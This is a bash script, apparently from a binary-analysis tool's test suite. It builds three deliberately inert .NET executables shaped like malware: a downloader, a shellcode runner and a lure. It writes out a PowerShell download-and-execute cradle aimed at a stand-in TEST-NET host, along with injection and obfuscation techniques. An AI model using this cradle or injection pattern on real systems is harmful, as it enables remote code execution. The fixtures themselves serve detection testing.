#!/usr/bin/env bash
# generate_dotnet_examples.sh — builds the inert .NET fixtures in examples/pe/
# from the C# sources in scripts/misc/dotnet-examples/.
#
#   examples/pe/dotnet-loader.exe   downloader / loader shape: URL, mutex, Run
#                                   key and a Base64 PowerShell cradle as string
#                                   literals; a Base64 resource holding the
#                                   inert Stage2 library it Assembly.Loads.
#   examples/pe/dotnet-runner.exe   P/Invoke runner shape: VirtualAlloc +
#                                   CreateThread over a static array of 0xCC
#                                   bytes, an injection set it declares,
#                                   ConfuserEx / SuppressIldasm markers and
#                                   members renamed to control characters.
#   examples/pe/dotnet-lure.exe     WinForms lure with a form .resources (text,
#                                   an image, a byte[] holding Stage2, a stream,
#                                   a Bitmap record) and Stage2 again as a
#                                   Costura resource (raw deflate).
#
# Nothing in them works as malware: hosts are .invalid or TEST-NET, the
# "shellcode" is int3 bytes, and Stage2 only prints a string.
#
# Needs the .NET 8 runtime with the Roslyn compiler and reference packs from
# NuGet (no SDK): DOTNET=~/tools/dotnet with pkgs/microsoft.net.compilers.toolset
# (4.11.0), pkgs/microsoft.netframework.referenceassemblies.net48 (1.0.3) and
# pkgs/microsoft.netcore.app.ref (8.0.11) unpacked under it
# (~/tools/README.md says how). csc runs with -deterministic, so the same
# compiler gives the same bytes.
#   bash scripts/misc/generate_dotnet_examples.sh
set -euo pipefail
REPO="$(cd "$(dirname "$0")/../.." && pwd)"
SRC="$REPO/scripts/misc/dotnet-examples"
OUT="$REPO/examples/pe"
D="${DOTNET:-$HOME/tools/dotnet}"
CSC="$D/pkgs/microsoft.net.compilers.toolset/tasks/netcore/bincore/csc.dll"
FX="$D/pkgs/microsoft.netframework.referenceassemblies.net48/build/.NETFramework/v4.8"
CORE="$D/pkgs/microsoft.netcore.app.ref/ref/net8.0"
W="$(mktemp -d)"
trap 'rm -rf "$W"' EXIT

csc_fx() { # out target sources/options...
  local out="$1" target="$2"; shift 2
  "$D/dotnet" "$CSC" -nologo -deterministic -noconfig -nostdlib -optimize+ -debug- -nowarn:CS0649,CS0169 -pathmap:"$REPO"=/src \
    -r:"$FX/mscorlib.dll" -r:"$FX/System.dll" -r:"$FX/System.Core.dll" -r:"$FX/System.Drawing.dll" \
    -r:"$FX/System.Windows.Forms.dll" -target:"$target" -out:"$out" "$@"
}

# Stage2: the inert library the others carry.
csc_fx "$W/helper.dll" library "$SRC/Stage2.cs"

# Loader: Stage2 as Base64 text in a resource; the cradle as UTF-16LE Base64.
python3 - "$W" <<'PY'
import base64, sys
w = sys.argv[1]
open(w + '/data.bin', 'wb').write(base64.b64encode(open(w + '/helper.dll', 'rb').read()))
cmd = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"
open(w + '/cradle.txt', 'w').write(base64.b64encode(cmd.encode('utf-16-le')).decode())
PY
sed "s|@CRADLE@|$(cat "$W/cradle.txt")|" "$SRC/Loader.cs" > "$W/Loader.cs"
csc_fx "$OUT/dotnet-loader.exe" exe -resource:"$W/data.bin",InvoiceViewer.data.bin "$W/Loader.cs"

# Runner: 600 int3 bytes as an array initialiser, then members renamed to
# control characters in the #Strings heap (same length, every use renamed).
python3 - "$SRC/Runner.cs" "$W/Runner.cs" <<'PY'
import sys
s = open(sys.argv[1]).read()
rows = []
for i in range(0, 600, 20):
    rows.append('                ' + ', '.join(['0xCC'] * 20) + ',')
open(sys.argv[2], 'w').write(s.replace('@CCBYTES@', '\n'.join(rows)))
PY
csc_fx "$W/runner.exe" exe "$W/Runner.cs"
python3 - "$W/runner.exe" "$OUT/dotnet-runner.exe" <<'PY'
import sys
b = bytearray(open(sys.argv[1], 'rb').read())
for name in (b'ObfInjectQ7', b'ObfPayloadQ7'):
    needle = b'\0' + name + b'\0'
    at = b.find(needle)
    assert at > 0 and b.find(needle, at + 1) < 0, name
    b[at + 1:at + 1 + len(name)] = bytes((1 + i % 8) for i in range(len(name)))
open(sys.argv[2], 'wb').write(bytes(b))
PY

# Lure: the form's .resources from MakeResources (run on .NET 8), Stage2 as
# a Costura resource (raw deflate).
"$D/dotnet" "$CSC" -nologo -deterministic -noconfig -nostdlib $(for f in "$CORE"/*.dll; do printf -- '-r:%s ' "$f"; done) \
  -target:exe -out:"$W/MakeResources.dll" "$SRC/MakeResources.cs"
echo '{"runtimeOptions":{"tfm":"net8.0","framework":{"name":"Microsoft.NETCore.App","version":"8.0.0"}}}' > "$W/MakeResources.runtimeconfig.json"
python3 - "$W" <<'PY'
import struct, sys, zlib
w = sys.argv[1]
def chunk(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)
png = b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', 2, 2, 8, 2, 0, 0, 0)) \
    + chunk(b'IDAT', zlib.compress(b'\0' + b'\xff\0\0' * 2 + b'\0' + b'\0\0\xff' * 2, 9)) + chunk(b'IEND', b'')
open(w + '/logo.png', 'wb').write(png)
c = zlib.compressobj(9, zlib.DEFLATED, -15)
open(w + '/costura.helper.dll.compressed', 'wb').write(c.compress(open(w + '/helper.dll', 'rb').read()) + c.flush())
PY
"$D/dotnet" "$W/MakeResources.dll" "$W/PdfReader.MainForm.resources" "$W/helper.dll" "$W/logo.png"
csc_fx "$OUT/dotnet-lure.exe" winexe -resource:"$W/PdfReader.MainForm.resources",PdfReader.MainForm.resources \
  -resource:"$W/costura.helper.dll.compressed",costura.helper.dll.compressed "$SRC/Lure.cs"

ls -l "$OUT"/dotnet-*.exe
